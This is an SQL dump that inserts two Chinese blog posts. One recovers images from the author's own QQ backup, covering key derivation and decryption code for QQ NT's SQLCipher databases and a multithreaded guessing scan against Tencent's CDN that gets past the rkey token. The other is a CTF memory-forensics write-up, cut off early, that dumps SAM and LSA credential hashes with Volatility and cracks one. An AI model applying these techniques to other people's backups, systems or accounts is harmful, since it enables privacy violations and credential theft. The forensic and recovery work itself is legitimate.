begin;
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (19,'手动拆解-qq-sqlcipher','手动拆解 QQ SQLCipher','> 本文记录的是对**我自己手机**备份数据的处理过程。文中的 QQ 号、UID、密钥、盐值打码处理

事情起因很简单：我从小米 12S Ultra 上导出了一份 QQ 的 MIUI 备份，想把它聊天记录里出现过的图片全导出来。备份 4.2 GB，我一开始的预期是用解压、进目录、全选、复制，实际折腾了一整晚，最后拿到 2996 张图——不到应有数量的一半。

> 设备：小米12S Ultra，OS版本 3.0.6.0.VLACNXM，Android 15

设置中搜索备份，进入我的设备 → 备份与恢复 → 手机备份恢复，输入本机锁屏密码后进入备份选项。

![a559f639d7f522e2eb7d8b45a21497ef](https://i.imgs.ovh/2026/11/12/ef99c12440e4fb75d05fb4a38bf8ac72.jpg)

QQ、微信都是独立的选项，选择QQ。目前我的手机上备份为 7.09G。

我手头刚好有一块自己做的移动硬盘，因此先连接OTG设备，然后直接写入我的移动硬盘，方便直接移动到电脑进行解密。

备份完毕，备份的文件导出到了MIUI\backup\AllBackup\YYYYMMDD_HHMMSS

里面除了 QQ 的备份，还有一份 `descript.xml`。

![2](https://i.imgs.ovh/2026/11/12/1addef0a8b498bc2eb50a5d5349734bd.png)

QQ 相关的有两个文件：

- QQ(com.tencent.mobileqq).bak   4,229,708,356 字节
- backup_qq.zip                    14,242,895 字节

`.bak` 用十六进制编辑器打开，前 68 个字节是纯文本：

![c466c518-3c74-4b0f-bf4a-15bcf6276341](https://i.imgs.ovh/2026/11/12/9e95b26e85ef2fab44c199c2a12e1ac4.png)

```
 MIUI BACKUP
 2
 com.tencent.mobileqq QQ
 102
 0
```

紧接着是一个标准的 Android Backup 头：

```
ANDROID BACKUP
5
0
none
```

其中，`none` 表示没加密，`0` 表示没压缩。也就是说，这个 `.bak` 本质上就是「68 字节的 MIUI 头 + 一个裸 tar 包」。tar 包的载荷从偏移 68 开始，共 4,229,708,288 字节，里面 23,000 个条目，文件数据合计 4,211,130,388 字节。

Python 的 `tarfile` 支持传入自定义 `fileobj`，写个偏移包装一下就能直接读，不用先 `dd` 出一个 4 GB 的中间文件：

```python
import io, tarfile

class OffsetFile(io.RawIOBase):
    def __init__(self, path, offset):
        self.f = open(path, "rb")
        self.f.seek(offset)

    def readable(self):
        return True

    def readinto(self, b):
        data = self.f.read(len(b))
        n = len(data)
        b[:n] = data
        return n

with open(BAK, "rb") as f:
    head = f.read(68)
    assert head.startswith(b"MIUI BACKUP")

tf = tarfile.open(fileobj=OffsetFile(BAK, 68), mode="r:")
for m in tf:
    if m.isfile():
        print(m.size, m.name)
```

遍历下来，绝大部分内容在 `apps/com.tencent.mobileqq/` 下，按前缀能分成几块：

- `db/`：648 MB，各种 SQLite 数据库，这是重点
- `f/`：1.81 GB，包括 944 MB 的 QQ 空间下载图片、313 MB 的 `vas_material_folder`（气泡、挂件素材）、2980 个表情文件
- `r/`：1.17 GB，热更新包、内置浏览器内核、主题 PNG
- `a/base.apk`：374 MB，APK 本体
- `sp/`：654 个 SharedPreferences XML

顺便说一句，`descript.xml` 里其实列了外置存储的路径：

```xml
<bakFile>/storage/emulated/0/Android/data/com.tencent.mobileqq/Tencent</bakFile>
<bakFile>/storage/emulated/0/Movies/QQ</bakFile>
```

看到这两行我当时还挺高兴，QQ 的聊天图片就存在 `Android/data/com.tencent.mobileqq/Tencent/MobileQQ/chatpic/` 下面，这不就齐了吗。

我先把 tar 里的文件名全部导出来，然后搜关键词：

```
chatpic   => 0
chatthumb => 0
chatimg   => 0
storage/emulated => 0
```

零命中。也就是说，尽管 `descript.xml` 白纸黑字写了 `Android/data/.../Tencent`，实际的 `.bak` 里一个外置目录的文件都没有。小米的备份只打了应用私有目录 `apps/`。靠，图片根本不在备份里。

那 `backup_qq.zip` 是什么？打开看，747 个条目，两个根目录：
- /MobileQQ    701 个（head/_hd 头像 107、newpoke 戳一戳 104+310、pe/res 12……）
- /QQfile_recv  46 个（.thumbnails 里十几个 JPG 缩略图）

全是头像、表情、戳一戳素材和零星的接收文件缩略图。没有 `chatpic`，没有 `chatthumb`，没有 `chatimg`。

顺手把整个 tar 里的图片数了一遍：6,669 张——`.png` 6,382、`.gif` 210、`.jpg` 61、`.jpeg` 14、`.webp` 2。内容全是主题 PNG、表情包、QQ 空间壁纸，没有一张是聊天里的照片。

到这里第一个结论就出来了：**这个备份里没有聊天图片文件**。想拿到图，只能从数据库里找出线索，再想别的办法。

`db/` 目录里有两套东西。旧的是 `2489043224.db`（32.8 MB）和 `3567869671.db`，这两个是标准 SQLite，文件头是 `SQLite format 3\0`，用 `sqlite3` 模块直接就能打开，182 张表，有 `mr_friend_xxx_New`、`recent` 这些老 QQ 的结构。但翻了翻，里面没有图片二进制，只有聊天文本和表情记录。

新的是 `db/nt_db/` 下两个账号目录，大账号那个有 92 个文件、610 MB，其中 `nt_msg.db` 一个就 421,671,936 字节。拿 `xxd` 看头部：

```
00000000: 5351 4c69 7465 2068 6561 6465 7220 3300  SQLite header 3.
00000010: 0400 1000 0000 0000 0000 0000 0000 0000
00000020: 5151 5f4e 5420 4442 2400 0000 1208 ...  QQ_NT DB$.....
```

注意第一行，是 `SQLite header 3` 而不是 `SQLite format 3`。就差一个单词，但 SQLite 百分之百会拒绝打开：

```
sqlite3.DatabaseError: file is not a database
```

我第一次看到这个报错的时候还以为是文件坏了，换了两个工具才确认是"头被人改过"。

0x20 处是 ASCII 的 `QQ_NT DB`，后面跟着一串 protobuf 风格的东西：`12 08` + 8 个可打印字符，然后 `1A 07 "1.1.0.1"`、`22 09 "HMAC_SHA1"`、`28 F4EED1C3 06`。

我当时的第一反应是去搜 `ntdb_unwrap`——GitHub 上确实有个项目专门解密 NTQQ 的数据库。但那个是给 Windows 版用的，文件格式和这里对不上；而且它处理的是另一套密钥获取逻辑。翻了一圈中文资料，最后有用的只有一篇个人博客，讲移动版 QQNT 的数据库结构。

关键结论就三条：

1. `nt_msg.db` = 1024 字节明文头 + 一个标准 SQLCipher 数据库；
2. 目录名是 `md5(uid)` 再拼 `nt_kernel` 做一次 md5；
3. 数据库口令是 `md5(md5(uid) + rand)`，`rand` 就藏在明文头的 `QQ_NT DB` 后面。

`nt_db` 下两个目录名都是 32 位十六进制：

```
nt_qq_79a7d11153c7df2098deb711f46310a8/   （主账号，610 MB）
nt_qq_2eeed13862ac7babc3666ca4dc5ca9b4/   （分账号，几 MB）
```

我手上并没有 uid，只有 QQ 号。但在 `f/uid/`、`f/user/`、`f/mmkv/` 的文件名里散落着 `u_` 开头的字符串，两个账号各一个。把它们代进公式验证：
```python
import hashlib
uid = "u_O9WV..."
h = hashlib.md5(uid.encode()).hexdigest()          # a821413a93f1a21926cb0b7775737614
print(hashlib.md5((h + "nt_kernel").encode()).hexdigest())
# 79a7d11153c7df2098deb711f46310a8  ← 和目录名一致
```

对上了。两个目录都能这样匹配到各自的 uid。

这里插一段弯路。在这之前，我一度以为密钥和 IMEI 有关——网上讲 QQ 数据库加密的帖子很杂，有说用 IMEI 的，有说用 MAC 的，还有说走 SSO 的。我手头正好有两个 IMEI，就拿它们试了 md5、sha1、各种拼接，一个都对不上。最后证明参与推导的只有 uid 和那段随机串，IMEI 从头到尾没派上用场。

接下来取 `rand`。在 `nt_msg.db` 前 1024 字节里找 `QQ_NT DB`，从它后面第 14 个字节开始取 8 个字符就是：

```python
head = open("nt_msg.db", "rb").read(1024)
i = head.find(b"QQ_NT DB")
rand = head[i + 14: i + 22]      # b''qasX...''
```

这 8 个字符是本机生成的，每台设备不一样。我这里的值打码成 `qasX****`。

口令就是：
```python
passphrase = hashlib.md5((uid_hash + rand.decode()).encode()).hexdigest()
# 32 位十六进制，比如 e09d40cbcab418a0809d38d183f27ed9
```

到这里，理论可行，开始解密。

Node 24 自带 `crypto`，AES、PBKDF2 都有，于是整个解密用 JS 写。

标准 SQLCipher 的参数大家都很熟：页大小 4096、PBKDF2-HMAC-SHA512 4000 轮、AES-256-CBC、每页尾部留 48 字节给 HMAC 和 IV。我照着写了一版，跑出来的第一页全是乱码。

问题出在"页内偏移"上。SQLCipher 的密文是从 salt 之后开始的，而 QQ 在这前面又塞了 1024 字节自定义头，所以真正的页边界不能简单按文件偏移切。试了几轮之后，正确的切法是这样的：

- 跳过前 1024 字节；
- 第 1 页：前 16 字节是 salt，密文是 `[16, 4048)`，IV 是 `[4048, 4064)`；解密后前 16 字节要换回 `SQLite format 3\0`；
- 第 N 页：密文是 `[0, 4048)`，IV 是 `[4048, 4064)`；
- 每页解密出 4048 字节明文，再补 48 个 0。

Node 里大概是这么几行：
```javascript
const PAGE = 4096;
const encKey = crypto.pbkdf2Sync(
  Buffer.from(md5(uidHash + rand), ''hex''),   // 32 字节
  salt, 4000, 32, ''sha512''
);

function decryptPage(buf, first) {
  const iv = buf.subarray(4048, 4064);
  const d = crypto.createDecipheriv(''aes-256-cbc'', encKey, iv);
  const body = Buffer.concat([
    d.update(buf.subarray(first ? 16 : 0, 4048)),
    d.final()
  ]);
  return first
    ? Buffer.concat([Buffer.from(''SQLite format 3\0''), body])
    : body;
}
```
判断有没有解对:

1. 第一页明文开头是不是 `SQLite format 3\0`；
2. 明文头里 offset 28 处的 4 字节大端整数（数据库页数）乘 4096，是不是等于文件大小减去 1024。

我这边解出来页数是 `0x19223`，即 102947 页，102947 × 4096 = 421,670,912，正好等于 `421,671,936 - 1024`。成了。

不过有个细节到现在也没完全解释清楚：解出来的 SQLite 头第 20 个字节是 `0x50`（80），意思是"每页保留 80 字节"。可我们实际留的是 48 字节，而且 SQL 头里的 `0x50` 如果是真的，页内布局会完全不同。我用 80 试过，整库是垃圾；用 48 反而是好的，`PRAGMA integrity_check` 返回 `ok`。所以最后就当它是 QQ 写错了——反正能读。

另外：SQLCipher 每页尾部还有 20 字节的 HMAC，理论上可以用来校验。我试了大半天，大小端都试了，SHA1/SHA512 都试了，key 长度 20/32/64 都试了，怎么算都对不上文件里的值。最后放弃校验，直接靠页数和 `integrity_check` 判断。这个问题留到文末。

现在回头看，这一步是整个项目里唯一一次靠"试"而不是靠"读文档"解决的。

标准 SQLCipher 的那套参数网上到处都是，但 QQ 在它前面加了一层自定义头、又把第一页的 salt 位置挪了，导致所有"抄作业"的版本都会失败。

`nt_msg.db` 旁边还有两个文件：
```
nt_msg.db-wal   5,673,272 字节
nt_msg.db-shm      32,768 字节
```

`.db` 本身是不含最近写入的，WAL 里 1377 帧才是增量。帧结构倒是不难：头部 32 字节（magic `37 7F 06 82`，大端），每帧 24 字节头 + 4096 字节页数据，页数据用同样的方式解密。

麻烦的是 salt。WAL 里每一代写入的 salt 都不一样，这个文件里混着好几代：

```
47bdd1cd/27cd7649  ×1
47bdd1cc/b49444c4  ×99
47bdd1cb/41bd124c  ×68
47bdd19a/5789a01a  ×34
47bdd157/bb717ec9  ×8
...
47bdca19/c20dea80  ×543
```

我一开始的想法很朴素：全部套上去，后写的覆盖先写的。结果 SQLite 报：

```
malformed database schema (sqlite_autoindex_ai_session_table_1) - orphan index
```

为什么会坏？因为那些"后写的"其实是**上一代 WAL 的残留**，salt 和当前 `.shm` 对不上，覆盖上去就把正常的页写坏了。

真正的答案在 `.shm` 里。`.db-shm` 是 WAL 索引文件，第 0 页有一个 48 字节的头部，用小端整数解析：
```
iVersion = 3007000
iChange  = 153
isInit   = 1
szPage   = 4096
mxFrame  = 1        ← 只有 1 帧有效
nPage    = 102947
salt     = 47bdd1cd / 27cd7649
```

`mxFrame=1`。SQLite 自己认为只有第 0 帧是有效的。于是我只把第 0 帧（页号 276）覆盖进去，`integrity_check` 立刻变成 `ok`。

顺带一提，我还试过用 WAL 头自带的校验和去验证帧的完整性，算出来怎么都对不上，这部分没能利用起来。

解密后的库 421 MB，`c2c_msg_table` 90,278 行，`group_msg_table` 29,499 行。表结构长这样：

```
[40001] 主键
[40002] [40003] 时间/序号
[40021] 会话 uid
[40030] [40033] 发送者
[40050] 时间戳
[40800] BLOB  ← 消息元素，protobuf
[40900] BLOB
```
图片的信息全在 `[40800]` 里。它是一段 protobuf，图片元素是字段 45402 的子消息。字段号很大，第一次看还以为是列号。

另外这些列名在 SQL 里必须加方括号，写成 `select [40800] from c2c_msg_table where [40800] is not null`，不加的话 SQLite 会把 `40800` 当成数字而不是列名。

库里的字段名就是数字，没有 schema 注释。我写了个最简 varint 解析器，把 key/value 拆出来：
```
def varint(b, i):
    v = s = 0
    while True:
        x = b[i]; i += 1
        v |= (x & 0x7f) << s
        s += 7
        if not x & 0x80:
            return v, i

def parse(buf):
    out, i = {}, 0
    while i < len(buf):
        k, i = varint(buf, i)
        f, w = k >> 3, k & 7
        if w == 0:
            v, i = varint(buf, i)
        elif w == 2:
            n, i = varint(buf, i)
            v, i = buf[i:i+n], i+n
        elif w == 5:
            i += 4; continue
        elif w == 1:
            i += 8; continue
        else:
            break
        out.setdefault(f, []).append(v)
    return out 
```

图片元素的几个关键字段：

| 字段          | 含义                                              |
| ------------- | ------------------------------------------------- |
| 45402         | 文件名，如 `A6B344DF3C9353F1273C84459FC80B2F.jpg` |
| 45405         | 文件大小                                          |
| 45406         | 16 字节 MD5                                       |
| 45411 / 45412 | 宽 / 高                                           |
| 45416         | 类型，1000 / 1001 / 2000 / 0 / 1002 / 1003 / 900  |
| 45503         | fileid                                            |
| 45802 / 45803 | 相对下载路径                                      |

第一个大坑是编码。`sqlite3` 默认按 UTF-8 解码 TEXT 列，但 QQ 这些列存的是 **GBK** 字节，直接读会抛：
```
UnicodeDecodeError: Could not decode to UTF-8 column 20002
```

解决办法是把连接设成 `con.text_factory = bytes`，自己拿到 bytes 后再按 utf-8 → gbk 的顺序尝试解码。

第二个坑是字段 45416 的类型值。1000 和 1001 好理解，2000 是什么我一直没完全弄明白（看数据像是某种"图片消息的另一种载体"），0 则是把语音、短视频、文件混在了同一个字段里——1,400 条里有 `.amr`、`.mp4`、`.slk`、`.zip`。所以"图片消息总数 19,179"这个数字是偏大的，真正的图片元素大概 17,779 条。

最后统计：私聊 12,684 条、群聊 6,495 条，时间从 2023-05-14 到 2026-11-11，去重后 10,081 个不同的 MD5。

在动手下载之前，我先确认了一件事：数据库里到底有没有图片二进制。

我把 `c2c_msg_table`、`group_msg_table` 的所有 BLOB 列，加上 `files_in_chat` 的 `[82305]`，全扫了一遍文件头——JPEG 的 `FF D8 FF`、PNG 的 `89 50 4E 47`、GIF 的 `47 49 46`，命中数 **0**。消息 BLOB 全是纯元数据。

`files_in_chat.db` 有 25,042 行，记录的是聊天里收发的文件，路径列明确写着：
```
/storage/emulated/0/Android/data/com.tencent.mobileqq/Tencent/MobileQQ/chatpic/chatthumb/<3位hex>/...
```

其中 12,770 行的路径是 `chatpic/chatthumb`，扩展名统计是 `.jpg` 3325、`.png` 1694，剩下 19,934 行没有扩展名（未下载的）。路径在，文件不在——正好印证了第二节的结论。

那就只剩一条路：从腾讯的服务器上把图拉下来。

第一反应是数据库里存的下载链接：
```
/download?appid=1406&fileid=...&spec=720
```
拼上 `https://multimedia.nt.qq.com.cn` 直接请求，返回：

```json
{"retcode":-5503010,"retmsg":"invalid rkey","retryflag":1}
```

`rkey` 是登录态下向服务器换的临时令牌，有效期一小时。我去 `f/mmkv`、`sp` 里翻了个遍，只有 `"rkey_expire_second":3600` 这种配置项，没有任何可用的 token——它本来就不落盘。

然后我注意到另一种链接形式。2023 年的老图片，数据库里存的是：

```
/offpic_new/3347153480//3347153480-4265708524-19AB48016CDDFD343BD9DF3B16D6641D/720?term=2&is_origin=0
```

这种是老的"群图片/私聊图片"CDN 路径，不需要 rkey。我拿一条试了一下：

```
HTTP 200, content-type: image/jpeg, 1218 bytes
```

能下。接下来是验证它到底覆盖多少。构造规则是：
```
https://multimedia.nt.qq.com.cn/offpic_new/{uin}//{uin}-0-{MD5}/720?term=2&is_origin=0
```

`uin` 是图片属主的 QQ 号，`{MD5}` 是数据库里那个 16 字节哈希的大写十六进制。我一开始担心中间的 `0` 是不是必须等于某个数字，实测发现随便填 0 也行，服务器只认 uin 和 MD5。

不过 uin 填谁很关键。我试过这些组合，全部 404：

- `/offpic_new/0//0-0-{MD5}/720`
- `/offpic_new/{会话对方}//{对方}-0-{MD5}/720`（当对方不是发送者时）
- `gchat.qpic.cn/offpic_new/...`（换域名也一样）
- `is_origin=1`、`spec=0/198/1024`

有效的 uin 优先级是：图片 fileid 里解析出来的属主 → 发送者 QQ → 会话对方 → 自己。

抽样的命中率大约一半：Cg 开头的 70 条里中 30 条，EhR 开头的 20 条里中 13 条，老式斜杠路径 10 条里中 8 条。

fileid 有三种形态，需要分别处理：

1. 老式斜杠：`/3347153480-4265708524-19AB...`，uin 和 MD5 都在里面；
2. `EhR...`：base64 的 protobuf，解开后字段 1 是 uin；
3. `Cg...`：同样是 base64 protobuf，字段结构更复杂——f1 是 uin，f2 是 20 字节（16 字节 MD5 + 4 字节附加），f4 是 appid（1406/1407），f5 是时间戳乘 10^6，f10 是 TTL（157680000 或 2678400），f11 是 16 字节。

写了个 varint 解析把 uin 抠出来。只算 1000 / 2000 / 1001 三种类型、且拿得到 MD5 的，去重后是 9,015 个不同的图片（比第七节的 10,081 少，差的那部分主要是类型 0 的语音/视频/文件，以及少数结构没认出来的元素）。每个配最多 4 个候选 uin，一共 23,802 个 (MD5, uin) 组合。

扫描用 24 个线程，每个组合发一次 GET，只读前 32 字节判断 magic。全部扫完 258 秒，命中 2,965 张，保存在 `recovered.json` 里。

下载阶段用 16 线程，校验文件头，按「私聊/群聊 → 会话名 → 时间_MD5前10位.jpg」的目录结构落盘。中途还遇到一个 `OSError: [WinError 123]`——某个群名里带控制字符，Windows 不让建目录，加了过滤才过。

最终 2,996 个文件，238.9 MB。

前后写了二十来个脚本，大部分是一次性的探针：试页偏移的、试 IV 位置的、试 uin 组合的。最后真正跑通全流程的只有五六个。中间有两次以为没路了，一次是 WAL 把库搞坏，一次是 rkey 那条路完全堵死，后来都绕过去了。

最后的结果：

| 指标               | 数值                    |
| ------------------ | ----------------------- |
| 数据库里的图片消息 | 19,179 条               |
| 成功导出           | 2,996 张 / 238.9 MB     |
| 覆盖的消息         | 9,143 条（47.7%）       |
| 去重后的图片       | 2,965 / 10,081（29.4%） |
| 涉及会话           | 92 个                   |

按年份拆开看，问题就很明显了：

| 年份 | 消息数 | 导出的 | 找回率 |
| ---- | ------ | ------ | ------ |
| 2023 | 2,089  | 1,769  | 85%    |
| 2024 | 3,756  | 2,531  | 67%    |
| 2025 | 3,049  | 799    | 26%    |
| 2026 | 10,285 | 3,950  | 38%    |

规律是：越老的图越容易拿回来。2023 年那批基本都走了老 CDN，链接直接能用；看起来 2024 年下半年开始 QQ 逐步切到 NT 上传通道，图片只认 `fileid + rkey`，公开路径上就查不到了。2026 年反而比 2025 年高一点，我猜是转发或重新上传时又走了老通道，但没证据。

一个群里 742 张、另一个私聊 625 张，这两个会话就占了三分之一。剩下的分布很碎，92 个会话里一半以上不到 10 张。

![3](https://i.imgs.ovh/2026/11/12/dd4e72dfff2a5839e90e0e444fe08509.png)

# 想要剩下的，怎么办？

如果你也遇到同样的情况，别在备份文件上继续死磕了，剩下那 6,000 多张在这个备份里是真的没有。可行的路子：

1. **手机还在、QQ 没卸载**：直接把 `Android/data/com.tencent.mobileqq/Tencent/MobileQQ/chatpic/chatthumb/` 整个目录拷出来。这是聊天图片的缩略图缓存（一般 200–700 px），文件数基本等于聊天里出现过的图片数；原图在 `chatpic/chatimg/`。数据线 MTP，或者用文件管理器压缩后分享都行。
2. **QQ 自带的迁移**：设置 → 通用 → 聊天记录备份与迁移 → 迁移到电脑，然后在电脑版 QQ 的 `Documents\Tencent Files\<QQ号>\Image\` 里找。
3. 对个别重要的会话，在手机上把图片点开一遍，触发重新下载，缓存落盘之后再按第 1 条拷出来。

写在这里，万一有人知道：

1. SQLCipher 的 HMAC 到底怎么算。我按标准算法（PBKDF2 派生 MAC key，对密文 + IV + 页号做 HMAC）试了各种组合，和文件里的值完全对不上。可能 QQ 改过这块，也可能我的页号编码不对。
2. 明文头里那 80 字节的保留区声明。按 48 解能过 `integrity_check`，按 80 解全是垃圾，说明 QQ 写 header 的时候就没打算让人按标准读。
3. 字段 45416 = 2000 到底是什么。它有文件名、MD5、尺寸，但下载行为和老图片不完全一样。
4. 为什么 2026 年的找回率比 2025 年高。样本里 2026 年的图有一部分能通过 `offpic_new` 拿到，2025 年的却几乎不行，这个时间线和"NT 上传"的假设有冲突。

整个流程留在 `_工作文件/` 里，主要几个：

- `list_bak.py`：解析 MIUI 头 + tar，输出文件清单
- `extract_dbs.py`：按前缀提取数据库和配置
- `decrypt_nt.js`：SQLCipher 手动解密，生成 `nt_msg.plain.db`
- `apply_wal2.js`：只应用 `.shm` 里 `mxFrame` 指定的有效帧
- `decrypt_all.js`：批量解密 `nt_db` 下的所有库
- `build_catalog.py`：解析 40800 元素，生成 19,179 行的图片清单
- `scan_all.py`：批量探测 `offpic_new`，输出 `recovered.json`
- `download_recovered.py`：下载并校验落盘

环境：Windows 11、Python 3.12.14、Node 24.21.0，没装任何第三方加密库。

---

最后提醒一句：这套方法只适用于处理自己的数据。数据库里除了图片还有聊天内容、联系人、位置信息，别拿去碰别人的备份。','本文记录的是对 我自己手机 备份数据的处理过程。文中的 QQ 号、UID、密钥、盐值打码处理 事情起因很简单：我从小米 12S Ultra 上导出了一份 QQ 的 MIUI 备份，想把它聊天记录里出现过的图片全导出来。备份 4.2 GB，我',ARRAY[]::text[],'published','2026-11-12',38) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (18,'2024-数信杯-内存取证-不安全的u盘-writeup','2024 数信杯 · 内存取证「不安全的U盘」WriteUp','# 2024 数信杯 · 内存取证「不安全的U盘」WriteUp

> 题目类型：Windows 内存取证 / PDF 漏洞分析 / 后渗透配置溯源  
> 检材：`WIN-T89OD3C9LOC-20231229-081734.raw`  
> 检材大小：2,147,483,648 字节（2 GB）  
> 检材 MD5：`0FE8080619436B5388DA7879710FDFF7`  
> 系统：Windows 7 SP1 x64（内核 6.1.7601）  
> 关键应用：Adobe Reader 9.0（`AcroRd32.exe`）、frp 客户端（`f.exe`）  
> 主要工具：Volatility 3 Framework 2.28.2、Python 3.14、PyPDF2、PyCryptodome、Capstone、PowerShell

---

## 0. 答案速览

| 题号   | 题目要求                                               | 最终答案                                                     | 长度 |
| ------ | ------------------------------------------------------ | ------------------------------------------------------------ | ---- |
| 第一题 | `test` 账户密码的明文                                  | **`hahaha123`**                                              | 9    |
| 第二题 | 导致中招的危险软件完整路径，去除空格                   | **`C:\ProgramFiles(x86)\Adobe\Reader9.0\Reader\AcroRd32.exe`** | 56   |
| 第三题 | 控制端 `ip:port`                                       | **`192.168.31.238:4444`**                                    | 19   |
| 第四题 | 后渗透配置中的攻击者公网 IP 与监听端口，格式 `ip_port` | **`118.180.126.13_6770`**                                    | 19   |

四题答案均与题目给出的长度约束完全一致。

---

## 1. 取证环境与工具准备

### 1.1 工作目录

```text
D:\CTF\Test\Items\
├── 题目.txt
├── List.md                                  ← 本 WP
├── 不安全的U盘_3ba0c570fac7eef3e90acc3eaabb5c8d\
│   └── WIN-T89OD3C9LOC-20231229-081734.raw   ← 2 GB 内存镜像
└── usb_analysis\                             ← 分析输出目录
    ├── pslist.txt
    ├── cmdline.txt
    ├── netscan.txt
    ├── malfind_1588.txt
    ├── hashdump.txt
    ├── lsadump.txt
    ├── filescan.txt
    ├── dump\
    │   ├── file.0xfa80032f8d30.0xfa8003257b30.DataSectionObject.README.pdf.dat
    │   └── file.0xfa80032f8d30.0xfa800315b010.SharedCacheMap.README.pdf.vacb
    ├── mem1588\pid.1588.dmp
    ├── mem3056\pid.3056.dmp
    ├── obj10_zlib.bin
    ├── obj12_js.js
    ├── shellcode.bin
    ├── parse_pdf.py
    ├── raw_pdf.py
    ├── scan_strings.py
    ├── scan_config.py
    ├── show_config.py
    └── scan_exe_paths.py
```

### 1.2 使用的工具及用途

| 工具         | 版本/形式                      | 用途                                                         |
| ------------ | ------------------------------ | ------------------------------------------------------------ |
| Volatility 3 | 2.28.2，命令 `vol`             | 进程、命令行、网络、注入内存、注册表哈希、LSA Secret、文件对象、进程内存转储 |
| Python       | 3.14                           | 大文件扫描、字符串提取、PDF 对象解析、shellcode 解码、路径长度校验 |
| PyPDF2       | Python 库                      | 解析 PDF 对象、`/OpenAction`、JS 对象                        |
| PyCryptodome | Python 库（`Crypto.Hash.MD4`） | 本地复算 NTLM（MD4 + UTF-16LE）                              |
| Capstone     | Python 库                      | 反汇编提取出的 shellcode                                     |
| PowerShell   | Windows PowerShell / pwsh      | 文件哈希、结果筛选、批量命令执行                             |
| ntlm.pw      | 在线 NTLM 反查                 | 对 `test` 的 NTLM 哈希做快速明文反查，再用本地 MD4 复算确认  |

> 说明：本机没有 GNU `strings` 命令，因此字符串提取使用 Python 正则脚本 `scan_strings.py`、`scan_config.py` 完成，分别处理 ASCII 和 UTF-16LE 两种编码。

### 1.3 Volatility 基础用法

本 WP 中统一使用下面的变量表示镜像路径：

```powershell
$IMAGE = "D:\CTF\Test\Items\不安全的U盘_3ba0c570fac7eef3e90acc3eaabb5c8d\WIN-T89OD3C9LOC-20231229-081734.raw"
```

Volatility 3 的插件位于 `windows.*` 命名空间，常用命令形式为：

```powershell
vol -f $IMAGE windows.pslist
vol -f $IMAGE windows.cmdline
vol -f $IMAGE windows.netscan
vol -f $IMAGE windows.filescan
vol -f $IMAGE windows.malfind --pid 1588
vol -f $IMAGE windows.registry.hashdump
vol -f $IMAGE windows.registry.lsadump
```

`vol --version` 在当前安装方式下会报未识别参数，但每个插件的输出头部均会打印：

```text
Volatility 3 Framework 2.28.2
```

因此可以确认版本为 **2.28.2**。

---

## 2. 案件总览：进程、命令行与网络

### 2.1 进程列表

执行：

```powershell
vol -f $IMAGE windows.pslist > .\usb_analysis\pslist.txt
```

关键进程如下（时间为 UTC）：

```text
PID   PPID  ImageFileName  Wow64  CreateTime
1616  1820  explorer.exe   False  2023-12-29 06:10:12
1588  1616  AcroRd32.exe   True   2023-12-29 07:49:36
2400  1588  cmd.exe        False  2023-12-29 07:55:27   （08:06:14 退出）
3056  1588  cmd.exe        True   2023-12-29 08:11:09
2676  1616  DumpIt.exe     True   2023-12-29 08:17:34
```

这里有两个非常重要的异常点：

1. `AcroRd32.exe` 是 32 位进程（`Wow64=True`），其父进程是 `explorer.exe`，说明它是用户双击 PDF 后启动的。
2. `AcroRd32.exe` 直接派生了两个 `cmd.exe`（PID 2400、3056），这不是 Adobe Reader 的正常行为，强烈提示 PDF 漏洞利用成功后执行了系统命令。

### 2.2 命令行

执行：

```powershell
vol -f $IMAGE windows.cmdline > .\usb_analysis\cmdline.txt
```

关键输出：

```text
1588  AcroRd32.exe  "C:\Program Files (x86)\Adobe\Reader 9.0\Reader\AcroRd32.exe" "C:\Users\test\Desktop\aaa\README.pdf"
3056  cmd.exe       C:\Windows\system32\cmd.exe
2676  DumpIt.exe    "C:\Users\test\Desktop\aaa\DumpIt.exe"
```

可以确认：

- 受害者打开的文件是 `C:\Users\test\Desktop\aaa\README.pdf`；
- 打开它的程序是 `C:\Program Files (x86)\Adobe\Reader 9.0\Reader\AcroRd32.exe`；
- 取证人员最后使用桌面上的 `DumpIt.exe` 抓取了内存镜像。

### 2.3 网络连接

执行：

```powershell
vol -f $IMAGE windows.netscan > .\usb_analysis\netscan.txt
```

最关键的 ESTABLISHED 连接：

```text
Offset      Proto  LocalAddr        LocalPort  ForeignAddr      ForeignPort  State        PID   Owner
0x7e4895a0  TCPv4  192.168.255.131  49166      192.168.31.238   4444         ESTABLISHED  1588  AcroRd32.exe
```

这条记录直接把“被控进程”和“控制端”关联起来：

- 被控主机：`192.168.255.131`
- 被控进程：`AcroRd32.exe`（PID 1588）
- 控制端：`192.168.31.238:4444`

因此第三题的答案应为 **`192.168.31.238:4444`**，长度为 19，正好符合题目约束。

> 备注：在 `AcroRd32.exe` 的进程内存中还可以看到字符串 `tcp://192.168.65.1:4444`，但它是 17 个字符，且没有对应的 ESTABLISHED 连接；结合题目给出的 19 字符长度约束，它不能是第三题答案。应以 `windows.netscan` 中实际 ESTABLISHED 的连接为准。

### 2.4 时间线

| 时间（UTC）         | 事件                                            |
| ------------------- | ----------------------------------------------- |
| 2023-12-29 06:05:38 | 系统启动                                        |
| 2023-12-29 06:10:12 | 用户 `test` 登录，`explorer.exe` 启动           |
| 2023-12-29 07:49:36 | `AcroRd32.exe` 打开 `README.pdf`，随后被注入    |
| 2023-12-29 07:55:27 | `AcroRd32.exe` 派生第一个 `cmd.exe`（PID 2400） |
| 2023-12-29 08:06:14 | PID 2400 退出                                   |
| 2023-12-29 08:11:09 | `AcroRd32.exe` 派生第二个 `cmd.exe`（PID 3056） |
| 2023-12-29 08:17:34 | 取证人员运行 `DumpIt.exe` 抓取内存              |

---

## 3. 第一题：`test` 账户密码

### 3.1 提取 SAM 中的 NTLM 哈希

使用 Volatility 3 的注册表哈希插件：

```powershell
vol -f $IMAGE windows.registry.hashdump > .\usb_analysis\hashdump.txt
```

输出：

```text
User           rid   lmhash                            nthash
Administrator  500   aad3b435b51404eeaad3b435b51404ee  31d6cfe0d16ae931b73c59d7e0c089c0
Guest          501   aad3b435b51404eeaad3b435b51404ee  31d6cfe0d16ae931b73c59d7e0c089c0
test           1000  aad3b435b51404eeaad3b435b51404ee  a06a10e99b2d8d53a7514fd0e73d42e1
```

目标账户：

```text
test:1000:aad3b435b51404eeaad3b435b51404ee:a06a10e99b2d8d53a7514fd0e73d42e1:::
```

